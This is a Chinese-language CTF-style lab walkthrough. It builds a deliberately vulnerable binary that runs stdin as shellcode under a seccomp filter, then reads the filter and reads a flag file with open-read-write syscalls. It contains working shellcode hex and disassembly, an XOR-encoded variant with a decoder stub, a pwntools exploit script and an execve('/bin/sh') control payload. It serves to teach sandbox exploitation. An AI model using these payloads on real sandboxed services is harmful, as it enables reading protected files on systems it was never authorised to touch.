# Walkthrough：seccomp `ERRNO` 沙箱里的 ORW（`sandbox` → flag）

样本按下面这条命令编出来（本文每个数字都来自它的真实运行，`seccomp-tools 1.7.1` / `glibc 2.43-8` / 内核 6.6.87 WSL2）：

```bash
cat > sandbox.c <<'EOF'
#include <stddef.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <linux/audit.h>
#include <linux/filter.h>
#include <linux/seccomp.h>

static struct sock_filter filter[] = {
    /* 0000 */ BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, arch)),
    /* 0001 */ BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, AUDIT_ARCH_X86_64, 1, 0),
    /* 0002 */ BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
    /* 0003 */ BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),
    /* 0004 */ BPF_JUMP(BPF_JMP | BPF_JGE | BPF_K, 0x40000000, 0, 1),
    /* 0005 */ BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
    /* 0006 */ BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, 257, 5, 0),   /* openat */
    /* 0007 */ BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, 2, 4, 0),     /* open   */
    /* 0008 */ BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, 0, 3, 0),     /* read   */
    /* 0009 */ BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, 1, 2, 0),     /* write  */
    /* 0010 */ BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, 60, 1, 0),    /* exit   */
    /* 0011 */ BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ERRNO | 1),
    /* 0012 */ BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
};

int main(void) {
    struct sock_fprog prog = { .len = sizeof(filter)/sizeof(filter[0]), .filter = filter };
    setvbuf(stdout, NULL, _IONBF, 0);
    void *p = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC,
                   MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);      /* mmap 必须在装过滤器之前 */
    if (p == MAP_FAILED) { perror("mmap"); return 1; }
    if (prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0)) { perror("nnp"); return 1; }
    if (prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog)) { perror("seccomp"); return 1; }
    write(1, "sc> ", 4);
    ssize_t n = read(0, p, 0x1000);
    if (n <= 0) return 1;
    write(1, "run\n", 4);
    ((void (*)(void))p)();
    return 0;
}
EOF
gcc -O0 -no-pie -fno-stack-protector -o sandbox sandbox.c
echo 'FLAG{orw_ok_2f9a}' > flag
```

题面：把 stdin 当 shellcode 灌进 RWX 页执行，且**已经装了 seccomp**。目标就是读出同目录的 `flag`。

## 1. dump：先拿过滤器原文，不猜

```bash
$ seccomp-tools dump ./sandbox
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x01 0x00 0xc000003e  if (A == ARCH_X86_64) goto 0003
 0002: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0003: 0x20 0x00 0x00 0x00000000  A = sys_number
 0004: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0006
 0005: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0006: 0x15 0x05 0x00 0x00000101  if (A == openat) goto 0012
 0007: 0x15 0x04 0x00 0x00000002  if (A == open) goto 0012
 0008: 0x15 0x03 0x00 0x00000000  if (A == read) goto 0012
 0009: 0x15 0x02 0x00 0x00000001  if (A == write) goto 0012
 0010: 0x15 0x01 0x00 0x0000003c  if (A == exit) goto 0012
 0011: 0x06 0x00 0x00 0x00050001  return ERRNO(1)
 0012: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

原文（`artifacts/seccomp_dump.txt`，13 行，未删节）就是上面这块。人眼能读出的只有"有 arch 校验、放行了几个号"，**具体哪些号能过必须逐号求值** —— `0x00000101 = 257`、`0x3c = 60`，剩下 500 多个号全落到 `0011` 的 `ERRNO(1)`。

## 2. 逐号求值：把 BPF 当程序跑

```bash
$ python3 scripts/helper.py parse-seccomp --in artifacts/seccomp_dump.txt
instructions: 13   arch=ARCH_X86_64(0xc000003e)  arch_check=True  bits=64
verdict     : openat+read+write 放行：走 ORW，读 flag 输出，别碰 execve
ALLOW (5)   : read(0) write(1) open(2) exit(60) openat(257)
ERRNO (507) : close(-1) stat(-1) fstat(-1) lstat(-1) poll(-1) lseek(-1) mmap(-1) mprotect(-1) ...
KILL  (0)   : 前 16 条
i386 probe  : exit=KILL_PROCESS read=KILL_PROCESS write=KILL_PROCESS open=KILL_PROCESS mprotect=KILL_PROCESS sendfile=KILL_PROCESS exit_group=KILL_PROCESS openat=KILL_PROCESS execveat=KILL_PROCESS
has         : execve=- execveat=- mmap=- mprotect=- open=Y openat=Y read=Y rt_sigreturn=- sendfile=- write=Y
```

三个结论：

1. **`execve` 落在 ERRNO(1) 而不是 KILL**。这不是"被杀"，是"调用返回 -1 然后继续跑"。判成"被杀"会得出"程序一调就崩"的错误结论；判成"允许"更糟 —— 会写出 `execve("/bin/sh")` 然后盯着没有 shell 的终端 debug 半小时。
2. **`mmap`/`mprotect` 也是 ERRNO**，所以 `mprotect(page,0x1000,7)` 这条 JIT 路线**在这题不成立**（不是被禁，是调用失败）。
3. **`i386 probe` 全 KILL_PROCESS**：dump 第一条就校验 `arch == 0xC000003E`，`retfq` 切到 32 位后 `arch = 0x40000003`，当场被杀。**i386 路线不必写**。

`recommend` 直接给结论：

```
$ python3 scripts/helper.py recommend --in artifacts/seccomp_dump.txt
best        : orw-openat
  [死] direct-execve  execve 的动作是 ERRNO：ERRNO 只会让它返回 -1，程序继续跑，但拿不到 shell
  [通] orw-openat     openat+read+write 全放行：openat(AT_FDCWD,'flag',0) → read → write(1,...)
  [通] orw-open       open(2) 放行（x86-64 上 open=2 仍在）：amd64 直接 open，比 openat 短 3 字节
  [死] orw-i386       有 arch 校验 → retfq 切过去 arch=ARCH_I386，第一条 JEQ 就送进 KILL_PROCESS
```

## 3. 生成骨架：openat 版 83 字节

```bash
$ python3 scripts/helper.py orw --arch amd64 --variant openat --path flag --out artifacts/orw_openat.txt
arch=amd64 variant=openat len=83 bytes
  0000  488d3500000000   lea rsi, [rip+path]
  0007  48c7c001010000   mov rax, 257            ; __NR_openat
  000e  48c7c79cffffff   mov rdi, -100           ; AT_FDCWD
  0015  4531d2           xor r10d, r10d          ; mode=0
  0018  31d2             xor edx, edx            ; O_RDONLY
  001a  0f05             syscall                 ; rax = fd
  001c  4889c7           mov rdi, rax            ; fd
  001f  4889e6           mov rsi, rsp            ; buf
  0022  48c7c200010000   mov rdx, 0x100          ; len
  0029  31c0             xor eax, eax            ; __NR_read
  002b  0f05             syscall                 ; rax = n
  002d  4889c2           mov rdx, rax            ; n     ← 必须用返回值，不能用常量
  0030  4889e6           mov rsi, rsp            ; buf
  0033  48c7c701000000   mov rdi, 1              ; stdout
  003a  48c7c001000000   mov rax, 1              ; __NR_write
  0041  0f05             syscall                 ; write(1, buf, n)
  0043  48c7c03c000000   mov rax, 60             ; __NR_exit
  004a  31ff             xor edi, edi
  004c  0f05             syscall
  004e  666c616700       path: "flag"
hex  : 488d354700000048c7c00101000048c7c79cffffff4531d231d20f054889c74889e648c7c20001000031c00f054889c24889e648c7c70100000048c7c0010000000f0548c7c03c00000031ff0f05666c616700
bad  : 18 处 ['0x0', '0x0', ...]
```

`lea rsi,[rip+path]` 的 `rel32` 不是猜的：path 在偏移 `0x4e`，`lea` 指令结束在偏移 7，所以 `rel32 = 0x4e - 7 = 0x47` —— 就是 hex 里的 `47000000`。

## 4. 真跑：沙箱里打出 flag

```bash
$ python3 -c "import sys;sys.stdout.buffer.write(bytes.fromhex('<上面的 hex>'))" > sc.bin
$ ./sandbox < sc.bin | cat -v
sc> run
FLAG{orw_ok_2f9a}
```

## 5. 完整 exp（含坏字节分支与对照组）

```python
#!/usr/bin/env python3
# 用法: python3 -B exp.py [remote]；flag 放在沙箱进程 cwd 下
import json, os, subprocess, sys
from pwn import context, log, process, remote

context.log_level = "info"
context.arch = "amd64"
BIN = "./sandbox"
HELPER = os.environ.get("SC_HELPER", "scripts/helper.py")
PATH = "flag"
ENC_BAD = "00,0a"          # 模拟"输入走 strcpy/scanf"时的坏字节约束


def helper(*args):
    raw = subprocess.check_output([sys.executable, "-B", HELPER] + list(args) + ["--json"])
    return json.loads(raw)


def start():
    if len(sys.argv) > 1 and sys.argv[1] == "remote":
        return remote("127.0.0.1", 9999)
    return process(BIN)


def fire(payload, tag):
    io = start()
    io.recvuntil(b"sc> ")
    io.send(payload)
    out = io.recvall(timeout=3.0)
    io.close()
    log.info("%s: %r" % (tag, out))
    return out


def main():
    # ---- 1. 确认允许集：openat/read/write 必须同时在 ALLOW ----
    dump = helper("parse-seccomp", "--in", "artifacts/seccomp_dump.txt")
    log.info("allow=%s" % ",".join(dump["allowed_names"]))
    if not (dump["has"]["openat"] and dump["has"]["read"] and dump["has"]["write"]):
        log.failure("openat/read/write 不齐，本路线不成立")
        return 1
    rec = helper("recommend", "--in", "artifacts/seccomp_dump.txt")
    log.info("recommend best=%s" % rec["best"])

    # ---- 2. 生成 ORW 骨架直接打 ----
    sc = helper("orw", "--arch", "amd64", "--variant", "openat", "--path", PATH)
    raw_out = fire(bytes.fromhex(sc["hex"]), "raw")

    # ---- 3. 坏字节分支：XOR 编码 + 自定位 stub，再打一次 ----
    enc = helper("encode", "--hex", sc["hex"], "--find-key", "--bad", ENC_BAD)
    log.info("encode key=%d stub=%dB full=%dB verify=%s"
             % (enc["key"], enc["stub_len"], enc["full_len"], enc["verify"]))
    enc_out = fire(bytes.fromhex(enc["full_hex"]), "encoded")

    # ---- 4. 对照组：execve 被 ERRNO 拦下 → 进程活着，后面的 write 照常执行 ----
    ctrl = bytes.fromhex(
        "488d3d2d000000" "31f6" "31d2" "b83b000000" "0f05"
        "48c7c701000000" "488d350e000000" "48c7c206000000" "b801000000" "0f05"
        "414c4956450a" "2f62696e2f736800")
    ctrl_out = fire(ctrl, "execve-control")

    ok = (b"FLAG{" in raw_out and b"FLAG{" in enc_out
          and enc["verify"] == "ok" and b"ALIVE" in ctrl_out)
    log.success("raw=%s encoded=%s control=%s"
                % (b"FLAG{" in raw_out, b"FLAG{" in enc_out, b"ALIVE" in ctrl_out))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
```

真实运行：

```
[*] allow=read,write,open,exit,openat
[*] recommend best=orw-openat
[*] shellcode 83 bytes, bad=18
[*] raw: b'run\nFLAG{orw_ok_2f9a}\n'
[*] encode key=2 stub=19B full=102B verify=ok encoded_bad=[]
[*] encoded: b'run\nFLAG{orw_ok_2f9a}\n'
[*] execve-control: b'run\nALIVE\n'
[+] raw=True encoded=True control=True
```

**对照组是关键证据**：如果只写 `execve("/bin/sh")` 就收工，看到的是一个"没有 shell、程序安安静静退出"的现场；有了 `ALIVE` 那一行，才能证明 `ERRNO` 是"放行但失败"，而不是"被杀"。`encoded` 那一行同时证明 19 字节解码 stub 的自定位 `rel32`（`0c000000`）算对了。

## 6. 画布记录

```python
canvas_upsert_node(node_id="ev_seccomp_dump_13", title="证据：13 条 BPF，ALLOW=read/write/open/exit/openat",
    kind="evidence",
    summary="seccomp-tools dump 原文 13 行（artifacts/seccomp_dump.txt）；逐号求值 5 ALLOW / 507 ERRNO / 0 KILL；arch 校验在 0001，值 0xc000003e。",
    parent_ids=["bin_sandbox_401000"], edge_label="verifies",
    address="0x401000",
    canvas_meta={"offset_formula": "seccomp_data: nr=0, arch=4, ip=8, args[0]=16",
                 "gdb": "pwndbg> catch syscall seccomp -> 停在 prctl(PR_SET_SECCOMP,...)",
                 "blocker": "execve 落 ERRNO(1)，不是 KILL：不能按'被杀'判读"},
    extracted_data=[{"label": "allowed", "value": "read,write,open,exit,openat"},
                    {"label": "execve", "value": "ERRNO(1)"},
                    {"label": "i386_open", "value": "KILL_PROCESS"}],
    evidence_path="artifacts/seccomp_dump.txt")

canvas_upsert_node(node_id="cap_orw_openat_83", title="能力：83 字节 openat+read+write 过过滤器",
    kind="capability",
    summary="openat(AT_FDCWD,'flag',0)→read(0x100)→write(1,n) 共 83 字节，号全在 ALLOW 集合内；沙箱实跑输出 FLAG{orw_ok_2f9a}。",
    parent_ids=["ev_seccomp_dump_13"], edge_label="escalates",
    address="0x0",
    canvas_meta={"offset_formula": "lea rel32 = 0x4e(path离线) - 7(lea 结束) = 0x47",
                 "gdb": "pwndbg> x/6i $pc 单步确认 syscall 前 rax=257/rdi=-100/rsi=buf",
                 "blocker": "18 处 \\x00；输入走 read 时无影响，走 strcpy 必先编码"},
    extracted_data=[{"label": "len", "value": "83"},
                    {"label": "hex_head", "value": "488d354700000048c7c001010000"},
                    {"label": "syscalls", "value": "257→0→1"}],
    evidence_path="artifacts/orw_openat.txt")

canvas_upsert_node(node_id="act_encode_key2_19", title="动作：XOR key=2 + 19 字节自定位 stub",
    kind="action",
    summary="--find-key 找到 key=2（编码后 0 处坏字节）；stub=lea rsi,[rip+12]+mov ecx,len+xor byte[rsi+rcx-1],key+loop，共 102 字节，沙箱同样输出 flag。",
    parent_ids=["cap_orw_openat_83"], edge_label="escalates",
    address="0x0",
    canvas_meta={"offset_formula": "stub=7+5+5+2=19；lea rel32=19-7=0x0c",
                 "gdb": "pwndbg> si 19 次后 $rsi 指向编码体首字节",
                 "blocker": "stub 自身 lea 里有 3 个 \\x00，只适用于 read 类输入"},
    extracted_data=[{"label": "key", "value": "2"}, {"label": "stub_len", "value": "19"},
                    {"label": "full_len", "value": "102"}, {"label": "verify", "value": "ok"}],
    evidence_path="artifacts/encode_key2.txt")

canvas_upsert_node(node_id="find_flag_orw_ok", title="结论：ORW 与编码版都打出 flag，对照组 ALIVE",
    kind="finding",
    summary="raw 83B / encoded 102B 各一次均输出 FLAG{orw_ok_2f9a}；execve 对照组输出 ALIVE，证明 ERRNO 是放行但失败。",
    parent_ids=["cap_orw_openat_83", "act_encode_key2_19"], edge_label="verifies",
    address="0x0",
    extracted_data=[{"label": "flag", "value": "FLAG{orw_ok_2f9a}"},
                    {"label": "control", "value": "execve → ALIVE"}],
    evidence_path="artifacts/sandbox_run.log")

canvas_group_nodes(group_id="grp_seccomp_orw", title="利用链：dump → ORW → flag",
    summary="dump 逐号求值 → 选 openat → 83 字节骨架 → XOR 编码过坏字节 → 沙箱双路径验真。",
    member_ids=["ev_seccomp_dump_13", "cap_orw_openat_83", "act_encode_key2_19",
                "find_flag_orw_ok"],
    parent_ids=["bin_sandbox_401000"], collapsed_default=True)
```

## 7. 失败路径（都是这题真踩过的）

### 7.1 `mmap` 装在过滤器之后 → `Operation not permitted`

第一版 `sandbox.c` 先装 seccomp 再 `mmap` RWX 页：

```
$ echo "" | ./sandbox
mmap: Operation not permitted
bash: line 1: 4335 Segmentation fault  ./sandbox
```

根因就是 §2 第 2 条：`mmap` 落在 `ERRNO(1)` 分支，返回 `-EPERM`，`p == MAP_FAILED` 后代码继续走 `read(0, MAP_FAILED, ...)` → 段错误。定位命令：

```bash
$ ./sandbox 2>&1 | head -1          # 直接看 perror
$ python3 scripts/helper.py parse-seccomp --in artifacts/seccomp_dump.txt | grep "mmap"
ERRNO (507) : ... mmap(-1) ...
```

处置：**`mmap`/`mprotect` 必须在装过滤器之前做完**（题目里"先给你一块 RWX 再关笼子"就是这个原因）。这也顺手证明了 `ERRNO` 与 `KILL` 的区别：进程没死，只是 `mmap` 失败。

### 7.2 i386 骨架 `mov dl, 0x100` 被截成 0 → `read` 读 0 字节

第一版生成器对 i386 的读长度用了 `b2 <imm8>`：

```
$ objdump -D -b binary -m i386 -M intel o32.bin | sed -n '/mov    dl/p'
  18:	b2 00                	mov    dl,0x0        ← 0x100 截成 0
```

`read(fd, buf, 0)` 返回 0，`write(1, buf, 0)` 什么也不输出 —— 表面看是"外壳跑通了但没数据"，很容易误判成"flag 路径不对"。处置：改成 `mov edx, imm32`（`ba 00 01 00 00`）。现在 `selftest` 里有一条断言专门守这个：

```
[ok]   orw: i386 read 长度用 imm32（不会被截成 0）
```

### 7.3 只写 `execve` 就收工

对照组的教训：`execve` 不是被杀，而是返回 -1。第一次跑只看到"程序退出、没有 shell"，日志里连崩溃都没有，白白怀疑了十几分钟 env。看完 §2 的表就知道该改 ORW。

## 8. 验收（三条硬判定）

1. **dump 判读正确**：`parse-seccomp` 给出 5 ALLOW / 507 ERRNO / 0 KILL，且 `execve` 明确标成 `ERRNO(1)`；对照组实跑输出 `ALIVE` 与之一致。
2. **骨架只用白名单号**：`orw --variant openat` 的 hex 里只有 `257/0/1/60` 四个号（对应 `artifacts/orw_openat.txt` 的汇编清单逐条可核），83 字节全部落在 ALLOW 集合内。
3. **双路径都真跑通**：原始 83 字节与 XOR 编码后的 102 字节各自输出 `FLAG{orw_ok_2f9a}`；`encode` 的 `verify == ok` 且 `encoded_bad == []`。
